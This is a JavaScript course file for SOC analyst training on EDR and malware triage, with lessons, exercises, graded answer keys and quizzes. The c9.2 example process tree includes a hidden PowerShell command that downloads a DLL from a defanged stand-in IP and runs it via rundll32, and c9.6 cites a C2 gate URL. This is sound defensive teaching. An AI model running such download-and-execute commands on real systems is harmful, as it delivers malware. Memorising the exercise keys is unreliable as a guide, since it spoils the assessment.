/* Course 9 — EDR and malware triage: lessons and module checkpoints */
window.SOC = window.SOC || {};
(function (S) {
  S.lessons = S.lessons || {}; S.quizzes = S.quizzes || {};
  const L = S.lessons, Q = S.quizzes;

  L["c9.1"] = [
    { id: "c9-1-a", t: "What an EDR does, and how it differs from antivirus", mins: 60,
      obj: ["Describe EDR telemetry, detection and response", "Contrast EDR with signature antivirus", "Know what an EDR does not see"],
      body: `
<figure><svg class="dia" viewBox="0 0 640 130" role="img" aria-label="EDR components">
<rect class="d1" x="10" y="40" width="140" height="50" rx="6"/><text x="20" y="62" font-size="13">Sensor on endpoint</text><text x="20" y="80" font-size="11">process, file, reg, net, auth</text>
<rect class="d2" x="180" y="40" width="130" height="50" rx="6"/><text x="190" y="62" font-size="13">Cloud / console</text><text x="190" y="80" font-size="11">stores telemetry</text>
<rect class="d3" x="340" y="40" width="130" height="50" rx="6"/><text x="350" y="62" font-size="13">Detection logic</text><text x="350" y="80" font-size="11">behaviour + intel</text>
<rect class="d4" x="500" y="40" width="130" height="50" rx="6"/><text x="510" y="62" font-size="13">Response</text><text x="510" y="80" font-size="11">isolate, kill, block</text>
<path class="dl" d="M150 65h30M310 65h30M470 65h30"/></svg></figure>
<table class="t stack"><thead><tr><th></th><th>Antivirus</th><th>EDR</th></tr></thead><tbody>
<tr><td data-l=""><b>Looks at</b></td><td data-l="AV">Files, mostly at write/execute</td><td data-l="EDR">Behaviour over time: process trees, command lines, network, registry, logons</td></tr>
<tr><td data-l=""><b>Detects with</b></td><td data-l="AV">Signatures, heuristics</td><td data-l="EDR">Behavioural rules, ML, intel, and your own queries</td></tr>
<tr><td data-l=""><b>Keeps</b></td><td data-l="AV">A verdict</td><td data-l="EDR">A searchable history (days to months)</td></tr>
<tr><td data-l=""><b>Responds</b></td><td data-l="AV">Quarantine the file</td><td data-l="EDR">Isolate host, kill process, block hash, collect package, live response</td></tr></tbody></table>
<h4>Blind spots</h4><ul><li>Hosts without a sensor (unmanaged devices, appliances, many servers in OT).</li><li>Tampering: attackers try to stop or uninstall sensors — a host that goes silent is a finding.</li><li>Activity inside legitimate processes (a browser session to a phishing page) looks normal.</li><li>Telemetry retention limits.</li></ul>`,
      res: ["lima", "wazuh"],
      practice: `<ol><li>Create a LimaCharlie free-tier organisation and install the sensor on your Windows and Linux VMs (see the course lab note on hardware).</li><li>Run <code>whoami</code>, <code>net user</code> and a PowerShell one-liner on the Windows VM and find them in the console's timeline.</li></ol>`,
      ex: { type: "mcq", prompt: "A host's EDR sensor stopped reporting at 02:14, ten minutes after an alert for credential dumping on it. What is the right reading?",
        o: ["A network blip — wait for it to come back", "A finding in itself: possible sensor tampering after a high-severity alert; escalate and check the host through other sources (network, identity logs)", "The alert was a false positive", "Normal overnight behaviour"],
        a: 1, model: "Option 2. Silence right after a serious alert is consistent with an attacker disabling the sensor. Treat it as part of the incident and look at the host from other data sources." },
      done: ["Exercise submitted", "EDR sensor deployed on both VMs (or a documented alternative)", "Your own test commands found in the console"] },
  ];

  L["c9.2"] = [
    { id: "c9-2-a", t: "The console workflow: alert, process tree, timeline", mins: 80,
      obj: ["Read an EDR process tree", "Find the parent of the thing that fired", "Use the device timeline around the alert"],
      body: `
<pre class="log">explorer.exe (r.diaz)
└─ msedge.exe
   └─ (download) Shipping_Label_7731.zip → Shipping_Label_7731.js
explorer.exe
└─ wscript.exe "C:\\Users\\r.diaz\\Downloads\\Shipping_Label_7731.js"      ← user double-clicked
   └─ powershell.exe -w hidden -c "iwr hxxp://198.51.100.140/ld -OutFile $env:APPDATA\\upd.dll"
   └─ rundll32.exe C:\\Users\\r.diaz\\AppData\\Roaming\\upd.dll,DllRegisterServer   ← alert fired here</pre>
<h4>Walk up, then down</h4><ol><li><b>Up:</b> the alert fired on rundll32. Its parent is wscript, whose parent is explorer — the user ran a script from Downloads. That is the cause.</li><li><b>Sideways:</b> how did the script arrive? The timeline shows msedge.exe writing the ZIP 40 seconds earlier — browser download (find the URL in the proxy or the file's Zone.Identifier stream).</li><li><b>Down:</b> what did the children do? Network connections, files written, registry Run keys, further processes.</li><li><b>Around:</b> device timeline ±30 minutes: other alerts, logons, USB, unusual network.</li></ol>
<h4>Fields that decide things</h4><p>Command line, image path, signer, hash prevalence (how many devices in your estate have this file — “1 device” is suspicious, “2,400 devices” suggests a deployed application), user, integrity level, and the parent's identity.</p>`,
      res: ["lima"],
      practice: `<ol><li>On your Windows VM run a harmless chain: open Word or Notepad++ → run cmd → run <code>powershell -c Get-Date</code>. Find the tree in the EDR console and screenshot it.</li><li>Note the fields the console shows for each node.</li></ol>`,
      ex: { type: "text", prompt: "An EDR alert fires on <code>powershell.exe -nop -w hidden -enc …</code>. The tree is <code>services.exe → svchost.exe -k netsvcs → taskhostw.exe → powershell.exe</code>. What does the parent chain tell you, and where do you look next?",
        keys: [["schedul|task", "recognises taskhostw / svchost netsvcs as scheduled-task execution"], ["persist", "links it to persistence"], ["4698|task scheduler|106|tasks folder|registered task|which task", "looks for the task definition / creation event"], ["decode|base64|cyberchef|utf-16", "decodes the command"], ["created|who|when|first", "finds when and by whom the task was created"], ["network|connect|child", "checks what the PowerShell did (network, children)"]],
        model: "taskhostw.exe under svchost (Schedule service) means a scheduled task launched PowerShell — persistence already in place, so the initial compromise happened earlier. Next: find which task (EDR task events, TaskScheduler/Operational 106/200/201, Security 4698, C:\\Windows\\System32\\Tasks), who created it and when; decode the base64 (UTF-16LE); check the PowerShell's network connections and children; then walk back from the task creation time to find how the attacker got in." },
      done: ["Exercise submitted", "You captured a process tree you generated yourself"] },
  ];

  L["c9.3"] = [
    { id: "c9-3-a", t: "Investigating an EDR alert: the questions in order", mins: 80,
      obj: ["Apply a fixed question order to every EDR alert", "Recognise when the tree tells you it is benign", "Write the verdict with the deciding fields"],
      body: `
<ol><li><b>What fired, on what, for whom?</b> Detection name, host role, user.</li><li><b>Who is the parent, and is that relationship normal?</b></li><li><b>Is the binary what it says?</b> Path, signer, hash prevalence, reputation.</li><li><b>What did it do?</b> Children, network, files, registry, logons.</li><li><b>How did it get there?</b> Download, email, USB, lateral movement, deployment tool.</li><li><b>Is it expected?</b> Change tickets, admin activity, software inventory, the owner.</li><li><b>Did it execute or only land?</b> Decides containment.</li><li><b>Verdict, severity, response.</b></li></ol>
<h4>When the tree says “benign”</h4><ul><li>Parent is a known deployment tool (SCCM <code>CcmExec.exe</code>, Intune management extension) and the binary is signed and widespread.</li><li>An admin's interactive session runs an approved script recorded in a change ticket.</li><li>A security tool's own scanner triggers credential-access rules (EDR, vulnerability scanners).</li></ul>
<p>Even then, confirm with a second source (ticket, owner, prevalence). “Looks admin-ish” is not evidence; “CHG-2240 approves this script for this admin today” is.</p>`,
      res: ["lima", "lolbas"],
      practice: `<ol><li>Generate three detections in your EDR with simulated attacks (e.g. Atomic Red Team tests for T1059.001 and T1053.005, run only in your VM) and investigate each with the eight questions. Keep the notes for the assignment.</li></ol>`,
      ex: { type: "text", prompt: "Alert “Credential access: LSASS memory read” on CV-IT-WS04. The reading process is <code>C:\\Program Files\\VendorEDR\\scanner.exe</code>, signed by the EDR vendor, present on 2,400 devices, parent services.exe, and it reads LSASS on all of them every day at 03:00. Write the verdict and what you record.",
        keys: [["benign|false positive|expected", "gives a benign verdict"], ["signed|vendor", "cites the signature"], ["2,?400|prevalence|all devices|every device", "cites prevalence"], ["03:00|daily|schedule|every day", "cites the regular schedule"], ["tun|exclu|vendor|rule", "recommends tuning or vendor review rather than ignoring"], ["no (isolat|action|containment)|do not isolate|close", "closes without containment"]],
        model: "Benign (false positive from the rule's perspective, or benign positive if your SOC counts security tooling that way): the reading process is the EDR vendor's own signed scanner, present on all 2,400 devices, started by services.exe, doing the same thing on every device at 03:00 daily. No containment. Record the deciding fields (signer, path, prevalence, schedule) and raise a tuning request scoped to that exact signed binary path — not a blanket LSASS exclusion." },
      done: ["Exercise submitted", "Three EDR detections investigated with the eight questions"] },
  ];

  L["c9.4"] = [
    { id: "c9-4-a", t: "Response actions at L1 — and the isolation decision", mins: 70,
      obj: ["Know isolate, kill process, block hash, quarantine and collect package", "Decide when to isolate and what it costs to be wrong", "Know which actions L1 takes alone and which need escalation"],
      body: `
<table class="t stack"><thead><tr><th>Action</th><th>Effect</th><th>Cost if wrong</th><th>Typical L1 rule</th></tr></thead><tbody>
<tr><td data-l="Action"><b>Isolate host</b></td><td data-l="Effect">Cuts all network except the EDR channel</td><td data-l="Cost">User cannot work; on a server, a service outage</td><td data-l="Rule">Workstation: yes, with evidence of execution or C2. Server or VIP: escalate first</td></tr>
<tr><td data-l="Action"><b>Kill process</b></td><td data-l="Effect">Stops one process</td><td data-l="Cost">Low; malware may respawn via persistence</td><td data-l="Rule">Yes</td></tr>
<tr><td data-l="Action"><b>Quarantine file / block hash</b></td><td data-l="Effect">Removes / prevents execution estate-wide</td><td data-l="Cost">Blocking a legitimate binary breaks it everywhere</td><td data-l="Rule">Yes for confirmed malicious, never for signed common software without approval</td></tr>
<tr><td data-l="Action"><b>Collect investigation package</b></td><td data-l="Effect">Grabs logs, autoruns, processes, network state</td><td data-l="Cost">None</td><td data-l="Rule">Yes — before cleanup</td></tr>
<tr><td data-l="Action"><b>Live response / remediation</b></td><td data-l="Effect">Shell on the host</td><td data-l="Cost">Evidence change, mistakes</td><td data-l="Rule">Tier 2</td></tr></tbody></table>
<h4>The isolation decision</h4><p>Isolate when there is evidence of <b>execution</b> or <b>active C2</b> on a host whose isolation your playbook allows. Do <b>not</b> isolate when the evidence shows the file only landed and was quarantined, when the activity is approved, or when the host is a server whose outage needs a business decision — escalate that instead. Write down the cost either way: “not isolating risks spread if execution was missed; mitigated by hash block and 24 h watch on the host.”</p>`,
      res: ["lima"],
      practice: `<ol><li>For each of the three detections you generated in C9.3, write the response you would take and whether you would isolate, with the cost if you are wrong.</li><li>Practise isolating and releasing your own test VM in the EDR console.</li></ol>`,
      ex: { type: "mcq", prompt: "EDR: a malicious DLL was written to a laptop's Downloads folder and quarantined on write; no process ever loaded it; no connections to its C2. Playbook: L1 may close malware-on-disk without execution after blocking. Best response?",
        o: ["Isolate the laptop and escalate", "Confirm quarantine, block the hash and the download source, check the rest of the estate for the hash, tell the user, close per playbook with a note — do not isolate", "Reimage the laptop", "Do nothing"],
        a: 1, model: "Option 2. No execution, no C2: isolation would cost a working day with no security gain. Block and hunt the indicators, document the reasoning and the residual risk." },
      done: ["Exercise submitted", "You isolated and released a test VM", "Isolation decisions written for your three detections"] },
  ];

  L["c9.5"] = [
    { id: "c9-5-a", t: "Safe handling of suspicious files: the rules you never break", mins: 45,
      obj: ["Set up an isolated analysis VM correctly", "Follow the handling rules for live samples", "Know the legal and policy limits"],
      body: `
<ul><li><b>Dedicated analysis VM</b> (e.g. a Windows VM with no shared folders, no clipboard sharing, no saved credentials), on <b>host-only or no network</b>.</li><li><b>Snapshot before</b>, revert after every sample.</li><li><b>Never on your host</b> or any work machine; never double-click to “see what it does”.</li><li>Keep samples <b>zipped with a password</b> (“infected” is the common convention) and with a non-executable extension.</li><li>Transfer by a controlled method (ISO or a read-only share you disconnect), not email.</li><li>Do not upload company or customer files to public services; check your organisation's policy for what you may submit.</li><li>Malware from MalwareBazaar is real; read its terms and use it only for analysis.</li></ul>
<div class="callout bad">Most real analyst mistakes are not exotic exploits: they are a sample opened on the wrong machine, a shared folder left mounted, or a URL clicked from the corporate browser.</div>`,
      res: ["bazaar", "lima"],
      practice: `<ol><li>Build your analysis VM checklist and take a clean snapshot.</li><li>Download one sample from MalwareBazaar <i>inside</i> the VM, verify its hash matches, and keep it zipped.</li></ol>`,
      ex: { type: "text", prompt: "List the five handling rules you would check before opening a MalwareBazaar sample, in the order you would check them.",
        keys: [["isolat|analysis vm|dedicated", "uses a dedicated isolated VM"], ["snapshot|revert", "snapshots first"], ["network|host-only|offline|no internet", "removes or restricts network"], ["shared folder|clipboard|drag", "disables shared folders/clipboard"], ["password|zip|infected|extension", "keeps samples zipped/renamed"], ["host|never on|work machine|corporate", "never on the host or work machines"]],
        model: "1) I am inside the dedicated analysis VM, not my host. 2) A clean snapshot exists and I will revert afterwards. 3) Network is host-only or off (or a controlled fake-internet), so the sample cannot reach the real internet or my LAN. 4) Shared folders, clipboard and drag-and-drop are disabled. 5) The sample stays zipped with a password and a non-executable name until the moment of analysis, and its hash matches the source." },
      done: ["Exercise submitted", "Analysis VM checklist written and clean snapshot taken"] },
  ];

  L["c9.6"] = [
    { id: "c9-6-a", t: "Static triage: hashes, strings, type, PE metadata, reputation", mins: 90,
      obj: ["Identify true file type versus extension", "Extract useful strings and IOCs", "Read PE metadata for packing, timestamps, imports and signatures"],
      body: `
<table class="t stack"><thead><tr><th>Step</th><th>Tool</th><th>Look for</th></tr></thead><tbody>
<tr><td data-l="Step">Hash</td><td data-l="Tool"><code>sha256sum</code>, <code>Get-FileHash</code></td><td data-l="Look">Lookup in VT / MalwareBazaar first</td></tr>
<tr><td data-l="Step">Type</td><td data-l="Tool"><code>file</code>, magic bytes, Detect It Easy</td><td data-l="Look"><code>MZ</code> in a “.pdf”; scripts; archives; installers</td></tr>
<tr><td data-l="Step">Strings</td><td data-l="Tool"><code>strings -n 6</code>, FLOSS</td><td data-l="Look">URLs, IPs, user agents, registry Run keys, file paths, mutexes, commands, ransom notes</td></tr>
<tr><td data-l="Step">PE metadata</td><td data-l="Tool">pestudio, Detect It Easy, <code>pefile</code></td><td data-l="Look">Section names (UPX0/UPX1), high entropy (&gt; 7.2 suggests packing), compile timestamp, imports (e.g. VirtualAlloc + WriteProcessMemory + CreateRemoteThread = injection), OriginalFilename vs actual name, signature</td></tr>
<tr><td data-l="Step">Signature</td><td data-l="Tool">Properties → Digital Signatures, <code>sigcheck</code></td><td data-l="Look">Valid, revoked, or a signer unrelated to the product name</td></tr></tbody></table>
<h4>Reading strings sceptically</h4><p>Packed samples show few readable strings; that itself is a finding. Strings found are leads, not proof of behaviour — a URL in strings may be a decoy. Confirm with dynamic analysis.</p>`,
      res: ["bazaar", "vt", "cyberchef"],
      practice: `<ol><li>Statically triage five MalwareBazaar samples in your VM: hash, type, strings, PE metadata, signature, VT. Record each in a table.</li></ol>`,
      ex: { type: "text", prompt: "Static facts: file <code>invoice.pdf.exe</code>, magic bytes <code>MZ</code>, sections UPX0/UPX1 with entropy 7.9, OriginalFilename <code>client32.exe</code>, unsigned, icon is a PDF icon, strings include <code>Software\\Microsoft\\Windows\\CurrentVersion\\Run</code> and <code>hxxp://198.51.100.140:8080/gate.php</code>. Summarise what each fact suggests and give a verdict with confidence.",
        keys: [["double extension|\\.pdf\\.exe|disguis|icon", "notes the double extension / disguise"], ["upx|pack|entropy", "notes packing"], ["client32|original ?filename|mismatch", "notes the OriginalFilename mismatch"], ["unsigned|signature", "notes unsigned"], ["run key|persist", "notes Run-key persistence"], ["198\\.51\\.100\\.140|gate|c2", "extracts the C2 URL"], ["malicious", "gives a malicious verdict"], ["high|medium", "gives a confidence"]],
        model: "Double extension plus a PDF icon on a PE file = deliberate disguise for users who hide extensions. UPX sections with 7.9 entropy = packed (hides code from static view). OriginalFilename client32.exe differs from the name it was delivered with. Unsigned. Strings show a Run-key persistence path and a gate.php C2 URL on port 8080 — typical of commodity stealers/loaders. Verdict: malicious, high confidence even before the sandbox (disguise + packing + persistence + C2). IOCs: hash, hxxp://198.51.100[.]140:8080/gate.php." },
      done: ["Exercise submitted", "Five samples statically triaged"] },
  ];

  L["c9.7"] = [
    { id: "c9-7-a", t: "Dynamic triage by sandbox: reading the report critically", mins: 70,
      obj: ["Submit safely and choose the right environment", "Extract IOCs from behaviour", "Spot sandbox evasion and over-confident verdicts"],
      body: `
<h4>Reading order</h4><ol><li><b>Process tree</b>: what spawned what; injected processes.</li><li><b>Network</b>: DNS, HTTP, IPs, ports — the C2 IOCs.</li><li><b>Files dropped</b> and their hashes.</li><li><b>Registry / persistence</b>: Run keys, services, tasks.</li><li><b>Signatures and verdict</b> last — after you have formed your own view.</li></ol>
<h4>Evasion and false comfort</h4><ul><li>Sleeps longer than the run, checks for VM artefacts, low CPU count, no user activity, wrong locale.</li><li>Needs a password (ZIP, document), a click, or command-line arguments.</li><li>C2 down at analysis time: no network ≠ no capability.</li></ul>
<h4>Static vs dynamic</h4><p>Compare: static strings gave you a candidate C2; the sandbox shows whether the sample really contacts it and what it drops. Agreement raises confidence; disagreement is something to report (“the gate.php URL in strings was not contacted during a 3-minute run”).</p>`,
      res: ["anyrun", "joe", "bazaar"],
      practice: `<ol><li>Find public sandbox reports for the five samples you triaged (search the hash; submit only if public submission is appropriate — these are public samples).</li><li>Write a two-column comparison: what static told you vs what the sandbox told you.</li></ol>`,
      ex: { type: "mcq", prompt: "A sandbox run of a suspected loader shows: process starts, sleeps, exits; no network; verdict “No threats detected”. Static analysis showed packing and a C2 URL. Best conclusion?",
        o: ["Benign — the sandbox found nothing", "Inconclusive dynamic result — likely sandbox evasion or a long sleep; rely on the static findings, try a longer run or a different environment, and keep the verdict malicious/medium", "Malicious — high confidence from the sandbox", "Corrupted file"],
        a: 1, model: "Option 2. Absence of behaviour in a short run is not evidence of innocence when static analysis already shows packing and a C2 URL." },
      done: ["Exercise submitted", "Static vs dynamic comparison for five samples"] },
  ];

  L["c9.8"] = [
    { id: "c9-8-a", t: "From alert to incident: the malware write-up", mins: 60,
      obj: ["Write a malware triage report Tier 2 can act on", "State execution status and scope clearly", "Include the false positive you dismissed correctly"],
      body: `
<pre class="log">EDR alert investigation — CV-SAL-LT09 — 2026-12-05
Verdict: True positive — malware delivered, NOT executed.   Severity: medium.   Isolated: no (reason below)
What fired: "Malicious script file" on Shipping_Label_7731.js, quarantined on write 10:02:05
How it arrived: msedge.exe download from hxxp://parcel-track-now[.]example/l/7731 at 10:01:58 (user r.diaz)
Execution: none — no wscript/cscript/powershell process referencing the file; no connection to 198.51.100[.]140
Sample: SHA-256 …; JS downloader → upd.dll via rundll32; Run key "OneDriveSync" (sandbox)
Scope: hash on 0 other devices; URL visited by 0 other users (proxy, 7 days)
Actions: hash + URL + C2 IP blocked; user informed; isolation not needed (no execution) — residual risk: none observed, 24 h watch
IOCs: …   ATT&amp;CK: T1204.002 (attempted), T1059.007, T1218.011, T1547.001 (from sandbox)</pre>
<p>The C9 assignment asks for three EDR alert write-ups, one a false positive correctly dismissed — write that one with the same care: what fired, why it is benign (signer, prevalence, ticket, owner), and the tuning recommendation.</p>`,
      res: ["lima"],
      practice: `<ol><li>Write up your three EDR investigations in this format (C9 assignment).</li></ol>`,
      ex: { type: "text", prompt: "Write the Verdict, Execution and Isolated lines for: EDR detected <code>upd.dll</code> loaded by rundll32 on CV-SAL-WS02 at 09:17, followed by connections every 120 s to 192.0.2.140.",
        keys: [["true positive|malicious", "gives a true-positive verdict"], ["executed|execution: yes|loaded|ran", "states execution occurred"], ["09:17|rundll32", "cites the execution evidence"], ["c2|192\\.0\\.2\\.140|beacon|120", "cites the C2 connections"], ["isolat(ed|e)?: yes|isolate", "isolates"], ["escalat|tier 2|high", "escalates / rates high"]],
        model: "Verdict: True positive — malware executed with active C2. Severity: high. Execution: yes — rundll32.exe loaded upd.dll at 09:17 (EDR process event), followed by connections every ~120 s to 192.0.2[.]140. Isolated: yes, via EDR at <time>, because execution and live C2 are confirmed on a workstation (playbook allows L1 isolation); escalated to Tier 2 with the investigation package collected." },
      done: ["Exercise submitted", "Three EDR write-ups including one correctly dismissed false positive (C9 assignment)"] },
  ];

  Q["c9.1"] = [
    { q: "Main difference between EDR and traditional AV?", o: ["EDR is free", "EDR records behaviour over time and supports investigation and response", "AV is cloud-based", "EDR only scans files"], a: 1, why: "Telemetry and response." },
    { q: "A sensor going silent right after a serious alert is:", o: ["Normal", "A finding — possible tampering", "A false positive", "A licensing issue"], a: 1, why: "Silence can be evidence." },
    { q: "Which is an EDR blind spot?", o: ["Process trees", "Devices without a sensor", "Command lines", "Network connections from monitored hosts"], a: 1, why: "No sensor, no telemetry." },
    { q: "EDR detection logic is mainly:", o: ["Only hashes", "Behavioural rules, ML and intel", "Manual review", "Firewall rules"], a: 1, why: "Behaviour first." },
  ];
  Q["c9.2"] = [
    { q: "An alert fires on rundll32. Your first move in the tree is:", o: ["Kill it", "Walk up to its parent and grandparent to find the cause", "Close", "Reimage"], a: 1, why: "Cause is upstream." },
    { q: "taskhostw.exe as a parent of PowerShell suggests:", o: ["A user double-click", "A scheduled task", "A service install", "Email"], a: 1, why: "Scheduled task execution." },
    { q: "Hash prevalence “1 device” means:", o: ["Deployed app", "Rare in your estate — worth scrutiny", "Signed", "Benign"], a: 1, why: "Rarity is a signal." },
    { q: "Where do you find how a file arrived?", o: ["Registry only", "Device timeline: file-creation event and its writing process (browser, mail client, USB)", "AV log only", "Nowhere"], a: 1, why: "Timeline shows the writer." },
  ];
  Q["c9.3"] = [
    { q: "Which question decides containment most directly?", o: ["What colour is the alert", "Did it execute or only land?", "Who is the user's manager", "How big is the file"], a: 1, why: "Execution changes everything." },
    { q: "“It looks like an admin” is:", o: ["Enough", "Not evidence — confirm with a ticket, owner or prevalence", "Always true", "A verdict"], a: 1, why: "Second source required." },
    { q: "A signed vendor scanner on 2,400 devices reading LSASS daily is likely:", o: ["Credential theft", "Expected security tooling — tune narrowly", "Ransomware", "Unknown"], a: 1, why: "Signer, prevalence, schedule." },
    { q: "Parent CcmExec.exe and a signed, widespread installer suggest:", o: ["Attack", "SCCM software deployment", "USB", "Phishing"], a: 1, why: "Deployment tool lineage." },
  ];
  Q["c9.4"] = [
    { q: "When should L1 isolate a workstation?", o: ["On every alert", "With evidence of execution or active C2, where the playbook allows", "Never", "Only on Fridays"], a: 1, why: "Evidence-based." },
    { q: "Isolating a production server:", o: ["Always L1's call", "Usually needs escalation — outage is a business decision", "Is free", "Is never done"], a: 1, why: "Cost of being wrong is high." },
    { q: "Why collect an investigation package before cleanup?", o: ["Licensing", "Cleanup destroys evidence Tier 2 needs", "It is faster", "No reason"], a: 1, why: "Preserve evidence." },
    { q: "Blocking a hash of signed, common software estate-wide:", o: ["Safe", "Breaks it everywhere — needs approval", "Recommended", "Has no effect"], a: 1, why: "Collateral damage." },
  ];
  Q["c9.5"] = [
    { q: "Network setting for the analysis VM?", o: ["Bridged to the LAN", "Host-only or none (or controlled fake internet)", "Corporate VPN", "Any"], a: 1, why: "Containment." },
    { q: "Before each sample you:", o: ["Update Windows", "Take or confirm a clean snapshot", "Disable the firewall", "Log in to email"], a: 1, why: "Revert after." },
    { q: "Common convention for storing samples:", o: ["Plain .exe on the desktop", "Password-protected zip (often “infected”)", "Email attachment", "USB stick"], a: 1, why: "Prevents accidental execution and AV deletion." },
    { q: "Most real analyst mistakes are:", o: ["Zero-days", "Opening samples on the wrong machine or leaving shares mounted", "Bad passwords", "Slow VMs"], a: 1, why: "Process discipline." },
  ];
  Q["c9.6"] = [
    { q: "Entropy 7.9 in a section suggests:", o: ["Plain text", "Packed or encrypted content", "A signature", "A small file"], a: 1, why: "High entropy = compressed/encrypted." },
    { q: "File named .pdf with magic bytes MZ is:", o: ["A PDF", "A Windows executable", "A ZIP", "A script"], a: 1, why: "MZ = PE." },
    { q: "Imports VirtualAlloc + WriteProcessMemory + CreateRemoteThread suggest:", o: ["Printing", "Process injection", "Networking", "Logging"], a: 1, why: "Classic injection triad." },
    { q: "A URL in strings proves:", o: ["The sample contacts it", "Nothing on its own — confirm dynamically", "It is benign", "C2 is down"], a: 1, why: "Strings are leads." },
  ];
  Q["c9.7"] = [
    { q: "Read a sandbox report in which order?", o: ["Verdict first", "Behaviour (process, network, files, persistence) first, verdict last", "Screenshots only", "Signatures only"], a: 1, why: "Form your own view." },
    { q: "No network activity in the sandbox means:", o: ["No C2 capability", "Possibly evasion, a long sleep, or C2 down — not proof", "Benign", "Broken sandbox"], a: 1, why: "Absence is weak evidence." },
    { q: "Static and dynamic disagree. You:", o: ["Pick one", "Report the disagreement and test further", "Ignore both", "Close"], a: 1, why: "Disagreement is information." },
    { q: "Best IOC source in a sandbox report?", o: ["The vendor logo", "Observed network connections and dropped files", "The verdict score", "Signature names"], a: 1, why: "Behaviour-derived IOCs." },
  ];
  Q["c9.8"] = [
    { q: "The most important line in a malware write-up for containment?", o: ["File size", "Execution status with evidence", "Compile time", "Icon"], a: 1, why: "Drives isolation." },
    { q: "Why include the isolation reasoning when you did not isolate?", o: ["Length", "So the residual risk and decision are reviewable", "Policy says so", "No reason"], a: 1, why: "Accountable decisions." },
    { q: "The C9 assignment requires one write-up that is:", o: ["Ransomware", "A false positive correctly dismissed with reasoning", "A zero-day", "Unfinished"], a: 1, why: "FP discipline." },
    { q: "Scope statement in a malware write-up covers:", o: ["The user's job", "Other devices with the hash and other users who reached the URL", "Weather", "Licence"], a: 1, why: "Is it bigger than one host?" },
  ];
})(window.SOC);
